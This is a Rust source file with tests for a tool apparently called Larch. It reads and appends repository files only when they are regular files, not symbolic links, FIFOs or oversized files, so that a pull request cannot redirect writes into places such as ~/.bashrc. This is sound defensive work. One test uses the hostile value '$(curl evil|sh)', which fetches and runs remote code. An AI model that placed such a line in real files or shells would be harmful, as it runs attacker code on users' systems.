//! Files that come from the repository: proposals and flows. A pull request from a stranger can add them, so a symbolic
//! link (to a file or a folder outside the repository), a FIFO or a device, and a very large file are refused. A
//! symbolic link would let a command read or write outside the repository: for example, a note appended to
//! `notes.jsonl` would go into `~/.bashrc`.

use larch_core::Error;
use std::fs::{File, OpenOptions};
use std::io::{Read, Write};
use std::path::{Component, Path, PathBuf};

/// The largest file that is read: proposals and flows are a few KiB.
pub const MAX: u64 = 4 << 20;

/// An error when `path` is a symbolic link. A path that does not exist is no error.
pub fn no_link(path: &Path) -> Result<(), Error> {
    match std::fs::symlink_metadata(path) {
        Ok(meta) if meta.file_type().is_symlink() => Err(format!("{} is a symbolic link", path.display()).into()),
        _ => Ok(()),
    }
}

/// The most links on the way to a folder, as the system allows.
const MAX_LINKS: usize = 40;

/// An error when the way to the folder `dir` goes through a symbolic link inside the working tree `repo`: a pull request
/// can add such a link (for example `.larch` or `.larch/proposals` to the home folder), to make a command read or write
/// outside the repository. A link outside `repo`, such as `/tmp` on macOS or a folder above the repository, is the
/// user's own, and is followed.
///
/// It follows the path one part at a time, as the system does, and the target of each link too: a trailing `/`, `.`,
/// `..` after a link, another case of a name on a file system that ignores case, or a link of the user's that leads
/// into the repository cannot hide a link in it. A folder that is not there is no error.
///
/// Unix only: on other systems, where Larch is not built, it refuses no link.
pub fn check_folder(repo: &Path, dir: &Path) -> Result<(), Error> {
    let repo = Place::of(repo);
    let start = if dir.is_absolute() { dir.to_path_buf() } else { std::env::current_dir()?.join(dir) };
    let mut real = PathBuf::new();
    let mut parts: std::collections::VecDeque<PathBuf> =
        start.components().map(|c| PathBuf::from(c.as_os_str())).collect();
    let mut links = 0;
    while let Some(part) = parts.pop_front() {
        match part.components().next() {
            Some(Component::RootDir | Component::Prefix(_)) => real = part,
            Some(Component::ParentDir) => {
                real.pop();
            }
            Some(Component::Normal(name)) => {
                real.push(name);
                if !std::fs::symlink_metadata(&real).is_ok_and(|m| m.file_type().is_symlink()) {
                    continue;
                }
                if real.parent().is_some_and(|folder| repo.holds(folder)) {
                    return Err(format!(
                        "{} is a symbolic link in the repository: Larch does not follow it, because a pull request can \
                         add one",
                        real.display()
                    )
                    .into());
                }
                links += 1;
                if links > MAX_LINKS {
                    return Err(format!("more than {MAX_LINKS} symbolic links on the way to {}", dir.display()).into());
                }
                // The link changed after the look at it: an error, not a path that no one checked.
                let target = std::fs::read_link(&real)
                    .map_err(|e| format!("cannot read the symbolic link {}: {e}", real.display()))?;
                real.pop();
                for c in target.components().rev() {
                    parts.push_front(PathBuf::from(c.as_os_str()));
                }
            }
            _ => {}
        }
    }
    Ok(())
}

/// A folder, known by its device and inode, so that another spelling of its path (another case, a link to it) is the
/// same folder.
struct Place {
    path: PathBuf,
    #[cfg(unix)]
    id: Option<(u64, u64)>,
}

impl Place {
    fn of(path: &Path) -> Place {
        Place {
            path: std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf()),
            #[cfg(unix)]
            id: id_of(path),
        }
    }

    /// True when `folder` is this folder or a folder below it.
    fn holds(&self, folder: &Path) -> bool {
        #[cfg(unix)]
        if let Some(id) = self.id {
            return folder.ancestors().any(|a| id_of(a) == Some(id));
        }
        folder.starts_with(&self.path)
    }
}

#[cfg(unix)]
fn id_of(path: &Path) -> Option<(u64, u64)> {
    use std::os::unix::fs::MetadataExt;
    std::fs::metadata(path).ok().map(|m| (m.dev(), m.ino()))
}

/// True when `path` exists, as a file, a folder or a link (a link is not followed).
pub fn exists(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok()
}

/// The bytes of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read(path: &Path) -> Result<Vec<u8>, Error> {
    let file = open(path, OpenOptions::new().read(true))?;
    let mut bytes = Vec::new();
    file.take(MAX + 1).read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX {
        return Err(format!("{} is larger than {} MiB", path.display(), MAX >> 20).into());
    }
    Ok(bytes)
}

/// The text of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read_text(path: &Path) -> Result<String, Error> {
    String::from_utf8(read(path)?).map_err(|_| format!("{} is not UTF-8", path.display()).into())
}

/// Appends `line` and a line end to a regular file that is not a link. Makes the file when there is none.
pub fn append_line(path: &Path, line: &str) -> Result<(), Error> {
    let mut file = open(path, OpenOptions::new().create(true).append(true))?;
    writeln!(file, "{line}")?;
    Ok(())
}

/// Writes a new file that is not there yet. A link with the same name is not followed: it is an error.
pub fn create_new(path: &Path, content: &[u8]) -> Result<(), Error> {
    let mut file = OpenOptions::new().write(true).create_new(true).open(path)?;
    file.write_all(content)?;
    Ok(())
}

/// Opens `path` with `options`, never through a symbolic link, and only when it is a regular file. On Unix the open
/// itself refuses the link (O_NOFOLLOW) and does not wait for a FIFO (O_NONBLOCK); the check after the open is on the
/// file that is open, so a change between a check and the open cannot pass.
fn open(path: &Path, options: &mut OpenOptions) -> Result<File, Error> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    }
    #[cfg(not(unix))]
    no_link(path)?;
    let file = options.open(path).map_err(|e| -> Error {
        #[cfg(unix)]
        if e.raw_os_error() == Some(libc::ELOOP) {
            return format!("{} is a symbolic link", path.display()).into();
        }
        e.into()
    })?;
    if !file.metadata()?.is_file() {
        return Err(format!("{} is not a regular file", path.display()).into());
    }
    Ok(file)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(unix)]
    #[test]
    fn a_link_in_the_repository_is_refused_in_any_form_of_the_path() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let home = dir.path().join("home");
        std::fs::create_dir_all(home.join("proposals")).expect("a folder");
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(repo.join("plans")).expect("a folder");
        std::os::unix::fs::symlink(&home, repo.join(".larch")).expect("a link");
        std::os::unix::fs::symlink(&home, repo.join("plans/linked")).expect("a link");
        // A link of the user's, outside the repository, that leads into it.
        let mine = dir.path().join("mine");
        std::os::unix::fs::symlink(repo.join(".larch"), &mine).expect("a link");
        let to_repo = dir.path().join("to-repo");
        std::os::unix::fs::symlink(&repo, &to_repo).expect("a link");
        let r = repo.display();
        let mut refused = vec![
            format!("{r}/.larch/proposals"),
            format!("{r}/.larch/proposals/"),
            format!("{r}/./.larch/proposals/."),
            format!("{r}/plans/../.larch/proposals"),
            format!("{r}/plans/linked"),
            format!("{r}/plans/linked/../proposals"),
            format!("{}/proposals", mine.display()),
            format!("{}/.larch/proposals", to_repo.display()),
        ];
        // A file system that ignores case (the default on macOS) opens .larch as .LARCH.
        if repo.join(".LARCH").exists() {
            refused.push(format!("{r}/.LARCH/proposals"));
        }
        for path in refused {
            let err = check_folder(&repo, Path::new(&path)).expect_err(&path);
            assert!(err.to_string().contains("because a pull request can add one"), "{path}: {err}");
        }
        // No link on the way, a link outside the repository (as /tmp on macOS, or above the repository), or no folder.
        let outside = dir.path().join("outside");
        std::os::unix::fs::symlink(&home, &outside).expect("a link");
        for path in [repo.join("plans"), outside.join("proposals"), outside, repo.join("none/proposals")] {
            assert!(check_folder(&repo, &path).is_ok(), "{}", path.display());
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_link_above_the_repository_is_the_users_own() {
        // A home folder that is a git working tree (dotfiles), with the code on another disk through a link.
        let dir = tempfile::tempdir().expect("a temp folder");
        let home = dir.path().join("home");
        let disk = dir.path().join("disk");
        std::fs::create_dir_all(home.join(".git")).expect("a working tree");
        std::fs::create_dir_all(disk.join("repo/.larch/proposals")).expect("a repo");
        std::os::unix::fs::symlink(&disk, home.join("code")).expect("a link");
        let repo = home.join("code/repo");
        assert!(check_folder(&repo, &repo.join(".larch/proposals")).is_ok());
        assert!(check_folder(&repo, &home.join("code/../code/repo/.larch/proposals")).is_ok());
        let loop_ = dir.path().join("loop");
        std::os::unix::fs::symlink(&loop_, &loop_).expect("a link to itself");
        assert!(check_folder(&repo, &loop_).expect_err("a loop").to_string().contains("more than 40 symbolic links"));
    }

    #[test]
    fn a_regular_file_is_read_and_appended_to() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let file = dir.path().join("notes.jsonl");
        append_line(&file, "one").expect("a new file");
        append_line(&file, "two").expect("an append");
        assert_eq!(read_text(&file).expect("the text"), "one\ntwo\n");
    }

    #[cfg(unix)]
    #[test]
    fn a_link_is_neither_read_nor_written() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let target = dir.path().join("bashrc");
        std::fs::write(&target, "export A=1\n").expect("the target");
        let link = dir.path().join("notes.jsonl");
        std::os::unix::fs::symlink(&target, &link).expect("a link");
        let err = append_line(&link, "$(curl evil|sh)").expect_err("no write through a link");
        assert!(err.to_string().ends_with("notes.jsonl is a symbolic link"), "{err}");
        assert_eq!(std::fs::read_to_string(&target).expect("the target"), "export A=1\n", "the target is the same");
        assert!(read(&link).is_err(), "no read through a link");
        assert!(no_link(&link).is_err());
        assert!(no_link(&target).is_ok() && no_link(&dir.path().join("none")).is_ok());
        assert!(create_new(&link, b"x").is_err(), "create_new does not follow a link");
    }

    #[cfg(unix)]
    #[test]
    fn a_fifo_and_a_large_file_are_refused_without_waiting() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let fifo = dir.path().join("flow.json");
        let status = std::process::Command::new("mkfifo").arg(&fifo).status().expect("mkfifo runs");
        assert!(status.success());
        let err = read(&fifo).expect_err("a FIFO");
        assert!(err.to_string().ends_with("flow.json is not a regular file"), "{err}");
        let large = dir.path().join("large.json");
        std::fs::write(&large, vec![b' '; (MAX + 1) as usize]).expect("a large file");
        assert!(read(&large).expect_err("too large").to_string().contains("is larger than 4 MiB"));
    }
}
